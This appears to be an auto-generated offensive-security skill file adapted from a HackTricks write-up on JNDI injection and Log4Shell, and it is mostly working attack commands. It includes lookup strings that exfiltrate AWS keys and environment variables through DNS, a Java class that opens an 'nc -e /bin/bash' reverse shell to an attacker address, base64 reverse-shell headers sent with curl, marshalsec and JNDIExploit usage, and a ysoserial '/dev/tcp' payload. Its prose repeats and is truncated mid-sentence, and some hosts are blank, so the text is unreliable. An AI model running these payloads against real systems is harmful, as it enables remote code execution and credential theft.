---
id: challenge-jndi-java-naming-and-directory-interface-log4shell-302bca
name: JNDI - Java Naming and Directory Interface & Log4Shell
description: CORBA (Common Object Request Broker Architecture) employs an Interoperable Object Reference (IOR) to uniquely identify remote objects. This reference includes essential information like: Type ID: Unique identifier for an interface. Codebase: URL for obtaining the stub class. Notably, CORBA isn't inherently vulnerable. Ensuring security typically involves: Installation of a Security Manager. Configuring the Security Manager to permit connections to potentially malicious codebases. This can be achieved through: Socket permission, e.g., permissions java.net.SocketPermission "*:1098-1099", "connec
category: web
triggers: [jndi - java naming and directory interface log4shell, path_traversal, unknown, jndi, java, naming, directory, interface, log4shell]
tools: [burpsuite, curl, wget, netcat, python, strings, file, docker]
artifacts: [.zip]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-63ea96ea67bb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# JNDI - Java Naming and Directory Interface & Log4Shell

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-63ea96ea67bb.json` (`TECH-D701B256B734449C`)
**Source validation:** `imported`

## When to use

- JNDI - Java Naming and Directory Interface & Log4Shell
- path_traversal
- Unknown

## Steps

### 1. **Local Discovery**

Search for local vulnerable versions of the library with:

```bash
find / -name "log4j-core*.jar" 2>/dev/null | grep -E "log4j\-core\-(1\.[^0]|2\.[0-9][^0-9]|2\.1[0-6])"
```

### 2. **Verification**

Some of the platforms listed before will allow you to insert some variable data that will be logged when it’s requested.\ This can be very useful for 2 things: To verify the vulnerability To exfiltrate information abusing the vulnerability For example you could request something like:\ or like ${jndi:ldap://jv-${sys:java.version}-hn-${hostName}.ei4frk.dnslog.cn/a} and if a DNS request is received with the value of the env variable, you know the application is vulnerable. Other information you co Documented artifact: ${env:AWS_ACCESS_KEY_ID} ${env:AWS_CONFIG_FILE} ${env:AWS_PROFILE} ${env:AWS_SECRET_ACCESS_KEY} ${env:AWS_SESSION_TOKEN} ${env:AWS_SHARED_CREDENTIALS_FILE} ${env:AWS_WEB_IDENTITY_TOKEN_FILE} ${env:HOSTNAME} ${env:JAVA_VERSION} ${env:PATH} ${env:USER} ${hostName} ${java.vendor} ${java:os} ${java:version} ${log4j:configParentLocation} ${sys:PROJECT_HOME} ${sys:file.separator} ${sys:java.class.path} ${sys:java.class.path} ${sys:java.class.version} ${sys:java.compiler} ${sys:ja

### 3. RCE - Marshalsec with custom payload

You can test this in the THM box: https://tryhackme.com/room/solar Use the tool marshalsec (jar version available here). This approach establishes a LDAP referral server to redirect connections to a secondary HTTP server where the exploit will be hosted: To prompt the target to load a reverse shell code, craft a Java file named Exploit.java with the content below: Compile the Java file into a class file using: javac Exploit.java -source 8 -target 8. Next, initiate a HTTP server in the directory

```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://:8000/#Exploit"
```

### 4. RCE - Marshalsec with custom payload (command 2)

You can test this in the THM box: https://tryhackme.com/room/solar Use the tool marshalsec (jar version available here). This approach establishes a LDAP referral server to redirect connections to a secondary HTTP server where the exploit will be hosted: To prompt the target to load a reverse shell code, craft a Java file named Exploit.java with the content below: Compile the Java file into a class file using: javac Exploit.java -source 8 -target 8. Next, initiate a HTTP server in the directory

```bash
public class Exploit {
    static {
        try {
            java.lang.Runtime.getRuntime().exec("nc -e /bin/bash YOUR.ATTACKER.IP.ADDRESS 9999");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

### 5. RCE - Marshalsec with custom payload (command 3)

You can test this in the THM box: https://tryhackme.com/room/solar Use the tool marshalsec (jar version available here). This approach establishes a LDAP referral server to redirect connections to a secondary HTTP server where the exploit will be hosted: To prompt the target to load a reverse shell code, craft a Java file named Exploit.java with the content below: Compile the Java file into a class file using: javac Exploit.java -source 8 -target 8. Next, initiate a HTTP server in the directory

```bash
${jndi:ldap://:1389/Exploit}
```

### 6. RCE - **JNDIExploit**

{% hint style="info" %} Note that for some reason the author removed this project from github after the discovery of log4shell. You can find a cached version in https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2 but if you want to respect the decision of the author use a different method to exploit this vuln. Moreover, you cannot find the source code in wayback machine, so either analyse the source code, or execute the jar knowing that you don'

```bash
wget https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/download/v1.2/JNDIExploit.v1.2.zip
unzip JNDIExploit.v1.2.zip
java -jar JNDIExploit-1.2-SNAPSHOT.jar -i {target_ip} -p 8888 # Use your private IP address and a port where the victim will be able to access
```

### 7. RCE - **JNDIExploit** (command 2)

{% hint style="info" %} Note that for some reason the author removed this project from github after the discovery of log4shell. You can find a cached version in https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2 but if you want to respect the decision of the author use a different method to exploit this vuln. Moreover, you cannot find the source code in wayback machine, so either analyse the source code, or execute the jar knowing that you don'

```bash
ldap://null:1389/Basic/Dnslog/[domain]
ldap://null:1389/Basic/Command/Base64/[base64_encoded_cmd]
ldap://null:1389/Basic/ReverseShell/[ip]/[port]
# But there are a lot more
```

### 8. RCE - **JNDIExploit** (command 3)

{% hint style="info" %} Note that for some reason the author removed this project from github after the discovery of log4shell. You can find a cached version in https://web.archive.org/web/20211210224333/https://github.com/feihong-cs/JNDIExploit/releases/tag/v1.2 but if you want to respect the decision of the author use a different method to exploit this vuln. Moreover, you cannot find the source code in wayback machine, so either analyse the source code, or execute the jar knowing that you don'

```bash
# Create a file inside of th vulnerable host:
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://{target_ip}:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9wd25lZAo=}'

# Get a reverse shell (only unix)
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://{target_ip}:1389/Basic/ReverseShell/{target_ip}/4444}'
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://{target_ip}:1389/Basic/Command/Base64/bmMgMTcyLjE3LjAuMSA0NDQ0IC1lIC9iaW4vc2gK}'
```

### 9. RCE - JNDI-Exploit-Kit

In a similar way to the previous exploit, you can try to use JNDI-Exploit-Kit to exploit this vulnerability.\ You can generate the URLs to send to the victim running: _This attack using a custom generated java object will work in labs like the THM solar room. However, this won’t generally work (as by default Java is not configured to load remote codebase using LDAP) I think because it’s not abusing a trusted class to execute arbitrary code._

```bash
# Get reverse shell in port 4444 (only unix)
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L {target_ip}:1389 -J {target_ip}:8888 -S {target_ip}:4444

# Execute command
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L {target_ip}:1389 -J {target_ip}:8888 -C "touch /tmp/log4shell"
```

### 10. RCE - ysoserial & JNDI-Exploit-Kit

This option is really useful to attack Java versions configured to only trust specified classes and not everyone. Therefore, ysoserial will be used to generate serializations of trusted classes that can be used as gadgets to execute arbitrary code (_the trusted class abused by ysoserial must be used by the victim java program in order for the exploit to work_). Using ysoserial or ysoserial-modified you can create the deserialization exploit that will be downloaded by JNDI: Use JNDI-Exploit-Kit t

```bash
# Rev shell via CommonsCollections5
java -jar ysoserial-modified.jar CommonsCollections5 bash 'bash -i >& /dev/tcp/{target_ip}/7878 0>&1' > /tmp/cc5.ser
```

### 11. RCE - ysoserial & JNDI-Exploit-Kit (command 2)

This option is really useful to attack Java versions configured to only trust specified classes and not everyone. Therefore, ysoserial will be used to generate serializations of trusted classes that can be used as gadgets to execute arbitrary code (_the trusted class abused by ysoserial must be used by the victim java program in order for the exploit to work_). Using ysoserial or ysoserial-modified you can create the deserialization exploit that will be downloaded by JNDI: Use JNDI-Exploit-Kit t

```bash
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -L {target_ip}:1389 -P /tmp/cc5.ser
```

### 12. Post-Log4Shell Exploitation

In this CTF writeup is well explained how it's potentially possible to abuse some features of Log4J. The security page of Log4j has some interesting sentences: From version 2.16.0 (for Java 8), the message lookups feature has been completely removed. Lookups in configuration still work. Furthermore, Log4j now disables access to JNDI by default. JNDI lookups in configuration now need to be enabled explicitly. From version 2.17.0, (and 2.12.3 and 2.3.1 for Java 7 and Java 6), only lookup strings i Documented artifact:

## Placeholders to review

`SNAPSHOT`, `YOUR`, `ATTACKER`, `ADDRESS`, `JNDI`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
